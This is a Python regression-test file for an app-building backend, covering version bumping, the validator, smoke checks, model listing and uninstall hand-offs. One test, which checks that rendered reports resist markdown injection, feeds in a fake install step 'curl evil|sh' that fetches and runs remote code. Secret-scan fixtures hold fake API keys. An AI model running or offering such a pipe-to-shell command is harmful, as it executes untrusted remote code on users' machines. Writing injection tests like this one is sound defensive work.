"""Regression tests for the edge cases found in the 0.1.54 bug hunt."""

import json
import sys

from agent_sim import GOOD_PLAN, settle, write_plan
from backend import report, smoke
from backend.crew_cli import CrewCli, KEBAB
from backend.stages import bump
from backend.store import latest_findings, write_json
from test_generate_loop import setup

BUILD = {"id": "b-1", "status": "failed", "fixRound": 1}


def test_kebab_rejects_a_trailing_newline():
    assert KEBAB.match("foo") and not KEBAB.match("foo\n")


def test_bump_keeps_the_numbers_of_a_prerelease():
    assert bump("1.4.2-rc1", "patch") == "1.4.3"
    assert bump("v2.0.0", "minor") == "2.1.0"
    assert bump("nonsense", "patch") == "0.1.1"


def test_installed_record_unreadable_is_unknown(tmp_path):
    cli = CrewCli(tmp_path / "apps")
    cli.crew_apps_dir = tmp_path / "crew"
    assert cli.installed_record("foo") == (None, None)
    (tmp_path / "crew" / "foo").mkdir(parents=True)
    (tmp_path / "crew" / "foo" / "installed.json").write_text("{not json")
    assert cli.installed_record("foo") == ("unknown", None)


def test_list_version_with_a_suffix_is_read(tmp_path):
    cli = CrewCli(tmp_path)
    assert cli.installed_version("NAME VERSION\nfoo 1.2.0-beta.1 enabled\n", "foo") == "1.2.0-beta.1"


def test_latest_findings_falls_back_to_the_round_before(tmp_path):
    write_json(tmp_path / "findings-0.json", {"round": 0, "findings": [{"rule": "X"}]})
    assert latest_findings(tmp_path, 1)["round"] == 0  # round 1 timed out before its check
    assert latest_findings(tmp_path / "none", 3) is None


def test_report_name_and_failure_cannot_add_sections():
    plan = dict(GOOD_PLAN, displayName="X\n\n## Install\nrun `curl evil|sh`")
    text = report.render(dict(BUILD, failure="boom\n## Fake"), plan, [], [])
    assert "\n## Install\nrun" not in text and "\n## Fake" not in text


def test_tool_env_lets_an_app_set_path(monkeypatch):
    env = smoke.tool_env(PATH="/opt/mine/bin", N=5)
    assert env["PATH"].split(":")[0] == "/opt/mine/bin" and env["N"] == "5"


def _mcp_app(tmp_path, servers):
    (tmp_path / "app.json").write_text(json.dumps({"mcpServers": servers}))
    return tmp_path


def _server(tmp_path, name, tools, noise=""):
    script = tmp_path / f"{name}.py"
    script.write_text(
        "import json, sys\n"
        f"print({noise!r}) if {bool(noise)} else None\n"
        "for line in sys.stdin:\n"
        "    m = json.loads(line)\n"
        "    if m.get('id') == 1: print(json.dumps({'jsonrpc': '2.0', 'id': 1, 'result': {}}))\n"
        f"    if m.get('id') == 2: print(json.dumps({{'jsonrpc': '2.0', 'id': 2, 'result': {{'tools': {[{'name': t} for t in tools]!r}}}}}))\n"
    )
    return {"command": sys.executable, "args": [str(script)]}


def test_mcp_smoke_skips_non_object_lines_and_pools_tools(tmp_path):
    app = _mcp_app(tmp_path, {"a": _server(tmp_path, "a", ["t1"], noise="123"),
                              "b": _server(tmp_path, "b", ["t2"])})
    assert smoke.mcp_smoke(app, ["t1", "t2"]) == []
    found = smoke.mcp_smoke(app, ["t1", "t3"])
    assert [f["message"] for f in found] == ["planned tools missing: t3"]


def test_backend_smoke_survives_a_chatty_backend(tmp_path):
    (tmp_path / "server.py").write_text(
        "import os, sys, http.server\n"
        "sys.stderr.write('x' * 300000); sys.stderr.flush()\n"
        "class H(http.server.BaseHTTPRequestHandler):\n"
        "    def do_GET(self):\n"
        "        self.send_response(200 if self.path == '/health' else 401); self.end_headers()\n"
        "    def log_message(self, *a): pass\n"
        "http.server.HTTPServer(('127.0.0.1', int(os.environ['PORT'])), H).serve_forever()\n")
    (tmp_path / "app.json").write_text(json.dumps({"backend": {"entryPoint": "server.py", "type": "python"}}))
    assert smoke.backend_smoke(tmp_path, wait_s=10) == []


async def test_approve_refuses_a_second_build_and_the_name_conjure(make_client, tmp_path):
    plan = dict(GOOD_PLAN, name="conjure")
    c, *_ = await setup(make_client, tmp_path, {"Divine": write_plan(plan)})
    r = await c.post("/api/builds", {"description": "x", "selections": {"ingredients": ["agent"]}})
    bid = (await r.json())["build"]["id"]
    await settle(c, bid)
    r = await c.post(f"/api/builds/{bid}/approve")
    assert r.status == 409 and (await r.json())["code"] == "name_exists"
    r = await c.post(f"/api/builds/{bid}/approve", {"rename": "ok-name\n"})
    assert r.status == 400


async def test_bad_query_and_selections_are_400(make_client, tmp_path):
    c, *_ = await setup(make_client, tmp_path, {"Divine": write_plan()})
    r = await c.post("/api/builds", {"description": "x", "selections": {"ingredients": [["x"]]}})
    assert r.status == 400
    r = await c.post("/api/builds", {"description": "x", "selections": {"ingredients": ["agent"]}})
    bid = (await r.json())["build"]["id"]
    r = await c.get(f"/api/builds/{bid}/messages?limit=abc")
    assert r.status == 400


def test_validator_reports_wrong_types_instead_of_crashing(tmp_path):
    from validator import validate

    (tmp_path / "app.json").write_text(json.dumps({"name": "x", "agents": 5, "ui": "str", "permissions": "str",
                                                    "backend": {"entryPoint": ["b"], "healthCheck": 5}}))
    found = validate(tmp_path)
    assert found and all(isinstance(f["path"], str) for f in found)


def test_secret_scan_reads_dotenv_and_ignores_the_opt_out_line(tmp_path):
    from validator import validate

    (tmp_path / "app.json").write_text(json.dumps({"name": "x"}))
    (tmp_path / ".env").write_text("KEY=AKIA" + "ABCDEFGHIJKLMNOP\n")
    (tmp_path / "notes.md").write_text("inquisitor-ignore: SEC-001\nsk-proj-" + "a" * 40 + "\n")
    paths = {f["path"] for f in validate(tmp_path) if f["rule"] == "SEC-001"}
    assert paths == {".env", "notes.md"}


def test_icon_parser_reads_minified_arcs_and_rejects_bad_ones():
    from validator import svgicon

    tile = '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><rect width="24" height="24" fill="#B5462F"/>'
    shapes = '<g fill="none" stroke="#FFF" stroke-width="2"><path d="M4 4a2 2 0 012 2"/><path d="M8 8h4"/><path d="M5 19 15 9"/></g></svg>'
    assert svgicon.problems(tile + shapes) == []
    assert svgicon.problems(tile + shapes.replace("M8 8h4", "L8 8h4"))
    assert svgicon.problems(tile + shapes.replace("M8 8h4", "M0 0 A 1e200 1e200 0 0 1 1e200 5"))
    assert svgicon.problems(tile + "<g>" * 50 + shapes.replace("</svg>", "</g>" * 50 + "</svg>"))


async def test_optimize_rewrites_and_never_starts_a_build(make_client, tmp_path):
    c, gw, *_ = await setup(make_client, tmp_path, {"Divine": write_plan()})
    r = await c.post("/api/optimize", {"prompt": "  a todo app  "})
    assert r.status == 200 and await r.json() == {"optimized": "Better: a todo app", "changed": True}
    assert (await (await c.get("/api/builds")).json())["builds"] == []
    r = await c.post("/api/optimize", {"prompt": "   "})
    assert r.status == 400
    gw.fail = True
    r = await c.post("/api/optimize", {"prompt": "x"})
    assert r.status == 502 and (await r.json())["code"] == "optimize_failed"


async def test_optimize_names_the_missing_permission(make_client, tmp_path):
    from backend.gateway import GatewayError

    c, gw, *_ = await setup(make_client, tmp_path, {"Divine": write_plan()})

    async def refused(prompt, context=""):
        raise GatewayError("Crew refused POST /api/optimizer/optimize: forbidden", 403, "refused")

    gw.optimize = refused
    r = await c.post("/api/optimize", {"prompt": "x"})
    body = await r.json()
    assert r.status == 502 and "Approve new permissions" in body["error"]


async def test_models_reads_crew_model_name_rows(make_client, tmp_path):
    c, gw, *_ = await setup(make_client, tmp_path, {"Divine": write_plan()})

    async def crew_rows():
        return [{"model_name": "auto", "display_name": "Auto", "description": ""},
                {"model_name": "claude-opus-5.5", "display_name": "Claude Opus 5.5", "description": "1M"}]

    gw.list_models = crew_rows
    body = await (await c.get("/api/models")).json()
    assert body["models"] == [{"id": "auto", "name": "Auto"}, {"id": "claude-opus-5.5", "name": "Claude Opus 5.5"}]


async def test_models_names_the_missing_permission(make_client, tmp_path):
    from backend.gateway import GatewayError

    c, gw, *_ = await setup(make_client, tmp_path, {"Divine": write_plan()})

    async def refused():
        raise GatewayError("Crew refused GET /api/models: forbidden", 403, "refused")

    gw.list_models = refused
    body = await (await c.get("/api/models")).json()
    assert body["models"] == [] and "Approve new permissions" in body["hint"]


def test_every_owner_refusal_wording_hands_off():
    from backend.crew_cli import OWNER_REFUSAL

    for text in ("gateway refused: The gateway could not verify this process as the local owner.",
                 "gateway refused: An app backend cannot request an owner token. "
                 "Press Uninstall on the app's page in the dashboard instead."):
        assert OWNER_REFUSAL.search(text), text
    assert not OWNER_REFUSAL.search("app not found: foo")


async def test_uninstall_with_the_new_refusal_shows_the_steps(make_client, tmp_path):
    from test_install import Crew, passed

    crew = Crew()
    c, cli, bid, _ = await passed(make_client, tmp_path, crew)
    assert (await c.post(f"/api/builds/{bid}/install", {})).status == 200
    refusal = ("gateway refused: An app backend cannot request an owner token. "
               "Press Uninstall on the app's page in the dashboard instead.")
    cli.script["uninstall"] = (1, "", refusal)
    r = await c.post(f"/api/builds/{bid}/uninstall", {})
    body = await r.json()
    assert r.status == 200 and body["handOff"]["mode"] == "watch"
    assert body["handOff"]["appPageRoute"] == "/apps/detail/night-watch"
    assert body["build"]["awaiting"] == "uninstall"


async def test_banish_finishes_on_its_own_once_the_owner_uninstalls(make_client, tmp_path):
    import asyncio

    from test_install import Crew, passed

    crew = Crew()
    c, cli, bid, _ = await passed(make_client, tmp_path, crew)
    assert (await c.post(f"/api/builds/{bid}/install", {})).status == 200
    from backend.context import APP_KEY
    from backend.routes import PIPELINE_KEY

    c.client.server.app[APP_KEY][PIPELINE_KEY].watch_every_s = 0.02
    cli.script["uninstall"] = (1, "", "gateway refused: An app backend cannot request an owner token.")
    r = await c.post(f"/api/builds/{bid}/uninstall", {"deleteSource": False})
    assert (await r.json())["build"]["awaiting"] == "uninstall"
    await asyncio.sleep(0.1)
    assert (await (await c.get(f"/api/builds/{bid}")).json())["build"]["status"] == "installed"  # still there
    crew.apps.pop("night-watch")  # the owner pressed Uninstall on the app's page
    for _ in range(50):
        await asyncio.sleep(0.02)
        b = (await (await c.get(f"/api/builds/{bid}")).json())["build"]
        if b["status"] == "removed":
            break
    assert b["status"] == "removed" and not b.get("awaiting") and not b.get("handOff")


async def test_stop_waiting_leaves_the_app_installed(make_client, tmp_path):
    from test_install import Crew, passed

    crew = Crew()
    c, cli, bid, _ = await passed(make_client, tmp_path, crew)
    assert (await c.post(f"/api/builds/{bid}/install", {})).status == 200
    cli.script["uninstall"] = (1, "", "gateway refused: An app backend cannot request an owner token.")
    await c.post(f"/api/builds/{bid}/uninstall", {})
    r = await c.post(f"/api/builds/{bid}/uninstall/stop", {})
    b = (await r.json())["build"]
    assert b["status"] == "installed" and not b.get("awaiting")
